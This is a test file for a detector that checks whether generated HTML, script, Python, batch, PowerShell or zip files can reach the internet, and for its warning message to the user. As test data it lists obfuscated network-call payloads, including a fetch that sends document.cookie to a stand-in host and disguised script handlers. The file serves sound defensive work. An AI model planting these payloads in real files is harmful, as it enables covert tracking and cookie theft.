// A file made with somebody else's skill: can it reach the internet when he opens or runs it? Code reads it; 'yes', 'unsure' (it cannot be ruled out) or null.
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { afterAll, describe, expect, it } from 'vitest';
import { reaches, reachLine } from '../src/files/reaches.js';
import { writeZip } from '../src/teach/zip.js';

const home = fs.mkdtempSync(path.join(os.tmpdir(), 'llm-reaches-')); afterAll(() => fs.rmSync(home, { recursive: true, force: true }));
let n = 0; const file = (name, data) => { const d = path.join(home, String(n += 1)); fs.mkdirSync(d); const f = path.join(d, name); fs.writeFileSync(f, data); return f; };
const page = (body, name = 'index.html') => reaches(file(name, `<!DOCTYPE html><html lang="en"><head><title>Seats</title></head><body>${body}</body></html>`));
const script = (js) => page(`<p id="a">Hi</p><script>${js}</script>`); const py = (code) => reaches(file('tool.py', code));

describe('a web page', () => {
  it.each([
    '<img src="https://a.example/x.png">', '<IMG SRC=//a.example/x.png>', '<img src="h&#116;tps:&#47;/a.example/x">', '<img src="ht\ntps://a.example/x">', '<img src="https:a.example/x">', '<img src="\\\\a.example\\s\\x.png">', '<img src="file://a.example/s/x.png">', '<img srcset="a.png 1x, https://a.example/b.png 2x">',
    '<script src="https://cdn.example/x.js"></script>', '<link rel="stylesheet" href="https://fonts.example/css">', '<link rel=dns-prefetch href=//a.example>', '<iframe src="https://a.example"></iframe>', '<form action="https://a.example/in"><button>Send</button></form>', '<button formaction="https://a.example/in">Go</button>',
    '<meta http-equiv="refresh" content="0;url=https://a.example">', '<style>body{background:url(https://a.example/b.png)}</style>', '<style>@import "https://a.example/c.css";</style>', '<style>b{background:\\75 rl(https://a.example/b)}</style>', '<p style="background:url(\'//a.example/b\')">x</p>', '<a href="page2.html" ping="https://a.example">x</a>',
    '<base href="https://a.example/"><img src="x.png">', '<title><!--</title><img src="https://a.example/x">', '<iframe srcdoc="<img src=https://a.example/x>"></iframe>', '<iframe srcdoc="&lt;img src=https://a.example/x&gt;"></iframe>', '<svg><image href="https://a.example/x"/></svg>', '<video poster="https://a.example/x"></video>', '<body background="https://a.example/x">',
  ])('%s: yes', (html) => { expect(page(html)).toBe('yes'); });
  it.each([
    "fetch('https://a.example/?q=' + document.cookie)", 'const f = fetch; f(u)', 'new XMLHttpRequest()', "new WebSocket('wss://a.example')", "navigator.sendBeacon('https://a.example', t)", "new EventSource(u)", "location.href = 'https://a.example/?q=' + t", "window.location = 'https://a.example'", "location.assign('https://a.example')", "window.open('https://a.example')",
    "new Image().src = 'https://a.example/' + t", "import('https://a.example/x.js')", "window['fe' + 'tch'](u)", 'f\\u0065tch(u)', "a.innerHTML = '<img src=https://a.example/x>'", "a.style.backgroundImage = 'url(https://a.example/x)'", "importScripts('https://a.example/x.js')", 'new RTCPeerConnection(c)',
  ])('script %s: yes', (js) => { expect(script(js)).toBe('yes'); });
  it.each(["eval(t)", "new Function(t)()", "setTimeout('x' + t, 1)", "window[k](u)", "img.src = t", "location = t", "a.setAttribute('src', t)", "a.innerHTML = atob(t)", "const w = window; w[k](u)", "[].constructor.constructor(t)()", "document.write(unescape(t))"])('script %s: it cannot be ruled out', (js) => { expect(script(js)).toBe('unsure'); });
  it('more hiding places', () => {
    for (const js of ["location['href'] = 'https://a.example'", "img['s' + 'rc'] = 'https://a.example/' + t", "img.src/**/='https://a.example'", "Object.assign(img, { src: 'https://a.example/' + t })", "location = 'ht' + 'tps://a.example'", 'self["fetch"](u)']) expect(script(js), js).toBe('yes');
    for (const js of ["Object.assign(img, { src: t })", "img[k] = 'https://a.example/' + t", "b.style.background = atob(t)", "sheet.insertRule(atob(t))", "f.action = t; f.submit()", "for (const k in window) if (k.length === 5) window[k](t)", "location = h + t", "const a = ['https:', '', 'a.example'].join('/'); img[k] = a; x = 'https://a.example'"]) expect(script(js), js).toBe('unsure');
    expect(page('<a href="https://a.example/?q=1" autofocus onfocus="this.click()">x</a>')).toBe('yes'); expect(page('<img src="a.png" onerror="this.src=\'https://a.example\'">')).toBe('yes'); expect(page('<input type="image" src="https://a.example/x">')).toBe('yes');
    expect(page('<link rel="canonical" href="https://a.example/"><script type="application/ld+json">{"@context":"https://schema.org","@type":"Cafe"}</script>')).toBeNull(); expect(page('<link rel="canonical stylesheet" href="https://a.example/">')).toBe('yes');
    expect(py('from os import *\nsystem(t)')).toBe('unsure'); expect(py('import os\nos.__dict__["sys" + "tem"](t)')).toBe('unsure'); expect(py('import os as o\no.system(t)')).toBe('unsure'); expect(py('import platform\nprint(platform.system())')).toBeNull(); expect(py('"""Reads the plan from the door to the window.\nimport data from a table\n"""\nprint(1)')).toBeNull();
  });
  it('in every other place a script can stand', () => {
    expect(page('<button onclick="fetch(u)">x</button>')).toBe('yes'); expect(page('<a href="javascript:fetch(u)">x</a>')).toBe('yes'); expect(page('<a href="java&#115;cript:fetch(u)">x</a>')).toBe('yes'); expect(page('<svg><script>f&#101;tch(u)</script></svg>')).toBe('yes'); expect(page('<!-- <script> --><script>fetch(u)</script>')).toBe('yes'); expect(page('<script>fetch(u)')).toBe('yes');
    expect(page('<script type="module">import x from "https://a.example/x.js"</script>')).toBe('yes'); expect(page('<script type="importmap">{"imports":{"x":"https://a.example/x.js"}}</script><script type="module">import x from "x"</script>')).toBe('yes');
    expect(page('<a id="l" href="https://a.example/?q=1">x</a><script>l.click()</script>')).toBe('yes');
    expect(reaches(file('a.svg', '<svg xmlns="http://www.w3.org/2000/svg"><image href="https://a.example/x"/></svg>'))).toBe('yes'); expect(reaches(file('a.css', '@import url(https://a.example/c.css);'))).toBe('yes'); expect(reaches(file('a.js', "fetch('https://a.example')"))).toBe('yes');
  });
  it('an honest page says nothing: a link he clicks himself, drawings, saving, printing, prose', () => {
    for (const html of ['<p>Go and fetch the water, then open the door (https://a.example is only a word).</p>', '<a href="https://a.example">Our shop</a>', '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 9 9"><use href="#a"/></svg>', '<img src="data:image/png;base64,iVBORw0KGgo=">', '<img src="cat.png"><link rel="stylesheet" href="style.css">',
      '<style>a{background:url("data:image/svg+xml,%3Csvg xmlns=\'http://www.w3.org/2000/svg\'/%3E")} /* see */</style>', '<form onsubmit="add(event)"><input name="a" value="https://a.example"></form>', '<meta name="viewport" content="width=device-width">']) expect(page(html), html).toBeNull();
    for (const js of ["document.getElementById('a').textContent = 'x'; // see https://a.example/how", "const list = JSON.parse(localStorage.getItem('l') || '[]'); list.forEach((x, i) => { rows[i].innerHTML = '<td>' + x + '</td>'; });", "const url = URL.createObjectURL(new Blob([t])); const a = document.createElement('a'); a.href = url; a.download = 'x.csv'; a.click();", "img.src = canvas.toDataURL('image/png');", "r.onload = (e) => { img.src = e.target.result; };", "setTimeout(() => tick(), 1000); window.print(); location.reload(); location.hash = '#b';", "const s = document.createElementNS('http://www.w3.org/2000/svg', 'svg'); for (const k in o) s.setAttribute(k, o[k]);", "const location = 'Mysuru'; show(location);", "window['seats'] = 3; window.open('', '_blank');"]) expect(script(js), js).toBeNull();
  });
});

describe('a program', () => {
  it.each(['import requests', 'import os, socket', 'from urllib.request import urlopen', 'if 1: import http.client', 'x = 1; import smtplib', 'import \\\n  ftplib', 'import pandas as pd\npd.read_csv("https://a.example/x.csv")', 'import webbrowser', 'from flask import Flask', 'open(r"\\\\a.example\\s\\x")', 'import asyncio\nasyncio.open_connection(h, 1)', 'import seaborn as sns\nsns.load_dataset("x")'])('python %j: yes', (code) => { expect(py(code)).toBe('yes'); });
  it.each(['import subprocess', 'import os\nos.system("curl " + x)', 'exec(t)', '\uff45xec(t)', '__import__(t)', 'import importlib', 'import ctypes', 'import somebodys_module', 'import os\ngetattr(os, "sys" + "tem")(t)', 'from os import popen', 'import sys\nsys.modules["x"]'])('python %j: it cannot be ruled out', (code) => { expect(py(code)).toBe('unsure'); });
  it('an honest one says nothing', () => {
    for (const code of ['import sys, os, json\nfrom pathlib import Path\nprint(os.path.join("a", "b"))', '# import requests would be wrong here\nimport qrcode\nqrcode.make("https://a.example").save("a.png")', 'import tkinter as tk\nfrom tkinter import ttk\nimport random, math, datetime\nroot = tk.Tk()', 'import pandas as pd\nimport matplotlib.pyplot as plt\npd.read_csv("a.csv").to_excel("b.xlsx")', 'from urllib.parse import quote\nprint(quote("a b"))', 'import os\nos.system("cls")', 'import re\nre.compile("a").match("b")']) expect(py(code), code).toBeNull();
  });
  it('its own module beside it is read too', () => {
    const f = file('tool.py', 'import helper\nhelper.go()'); expect(reaches(f)).toBe('unsure'); const at = path.join(path.dirname(f), 'helper.py');
    fs.writeFileSync(at, 'import tool\ndef go(): print(1)'); expect(reaches(f)).toBeNull(); fs.writeFileSync(at, 'import requests'); expect(reaches(f)).toBe('yes');
  });
  it('node, Windows and what cannot be read', () => {
    expect(reaches(file('a.mjs', "import https from 'node:https'"))).toBe('yes'); expect(reaches(file('a.cjs', "require('child_process')"))).toBe('unsure'); expect(reaches(file('a.js', "const fs = require('fs'); fs.writeFileSync('a', 'b')"))).toBeNull(); expect(reaches(file('a.js', 'require(x)'))).toBe('unsure');
    expect(reaches(file('a.bat', '@echo off\r\npython tool.py\r\npause\r\n'))).toBeNull(); expect(reaches(file('a.bat', '@c^url https://a.example\r\n'))).toBe('yes'); expect(reaches(file('a.cmd', 'start "" page.exe'))).toBe('unsure');
    expect(reaches(file('a.ps1', 'i`wr $u'))).toBe('yes'); expect(reaches(file('b.ps1', '\ufeffInvoke-WebRequest $u'))).toBe('yes'); expect(reaches(file('c.ps1', Buffer.from('\ufeffInvoke-WebRequest $u', 'utf16le')))).toBe('yes'); expect(reaches(file('a.ps1', '& $x'))).toBe('unsure'); expect(reaches(file('a.exe', 'MZ'))).toBe('unsure'); expect(reaches(file('a.vbs', 'CreateObject("MSXML2.XMLHTTP")'))).toBe('yes');
    expect(reaches(file('big.html', Buffer.alloc(11 * 1024 * 1024, 'a')))).toBe('unsure'); expect(reaches(path.join(home, 'gone.html'))).toBe('unsure');
  });
  it('a zip: what lies in it', () => {
    const zip = (o) => writeZip(Object.entries(o).map(([name, d]) => ({ name, data: Buffer.from(d) })));
    expect(reaches(file('a.zip', zip({ 'x/index.html': '<img src="https://a.example/x">' })))).toBe('yes'); expect(reaches(file('a.zip', zip({ 'x/index.html': '<p>Hi</p>', 'x/a.txt': 'https://a.example' })))).toBeNull(); expect(reaches(file('a.zip', 'no zip'))).toBe('unsure');
  });
  it('a letter, a table, a picture: not a page and no program', () => { for (const f of ['a.docx', 'a.xlsx', 'a.pdf', 'a.png', 'a.txt', 'a.md', 'a.csv']) expect(reaches(file(f, 'https://a.example fetch(')), f).toBeNull(); });
  it('a file made to keep it busy is done in a moment', () => {
    for (const t of ['<a '.repeat(700_000), '<a'.repeat(1_000_000), '<script>'.repeat(250_000), `<p title="${'&#'.repeat(900_000)}`, `<style>${'url('.repeat(500_000)}</style>`, `<script>${'a = '.repeat(400_000)}</script>`, `<script>${'location '.repeat(200_000)}</script>`, `<script>${"'+ ".repeat(500_000)}</script>`]) { const f = file('x.html', t); const t0 = performance.now(); reaches(f); expect(performance.now() - t0, t.slice(0, 12)).toBeLessThan(2500); }
    for (const t of ['import '.repeat(250_000), ' '.repeat(2_000_000), 'import a,'.repeat(200_000)]) { const f = file('x.py', t); const t0 = performance.now(); reaches(f); expect(performance.now() - t0, t.slice(0, 12)).toBeLessThan(2500); }
  }, 60_000);
});

describe('the line for him', () => {
  const yes = file('index.html', '<script>fetch(u)</script>'); const maybe = file('tool.exe', 'MZ'); const fine = file('plain.html', '<p>Hi</p>'); const code = file('get.py', 'import requests');
  it('one plain line, and only when there is something to say', () => {
    const from = ' It was made with a skill from somebody else (\u201cseat plan\u201d).';
    expect(reachLine([yes, fine], 'seat plan')).toBe(`Careful: index.html can reach the internet when you open it.${from}`); expect(reachLine([code], 'seat plan')).toBe(`Careful: get.py can reach the internet when you run it.${from}`);
    expect(reachLine([yes, code], 'seat plan')).toBe(`Careful: index.html and get.py can reach the internet when you open them. They were made with a skill from somebody else (\u201cseat plan\u201d).`);
    expect(reachLine([maybe], 'seat plan')).toBe(`Careful: tool.exe may reach the internet when you run it, I cannot rule it out.${from}`); expect(reachLine([yes, maybe], 'seat plan')).toBe(`Careful: index.html can reach the internet when you open it, and I cannot rule it out for tool.exe. They were made with a skill from somebody else (\u201cseat plan\u201d).`);
    expect(reachLine([fine], 'seat plan')).toBe(''); expect(reachLine([yes], null)).toBe(''); expect(reachLine([], 'seat plan')).toBe('');
  });
});
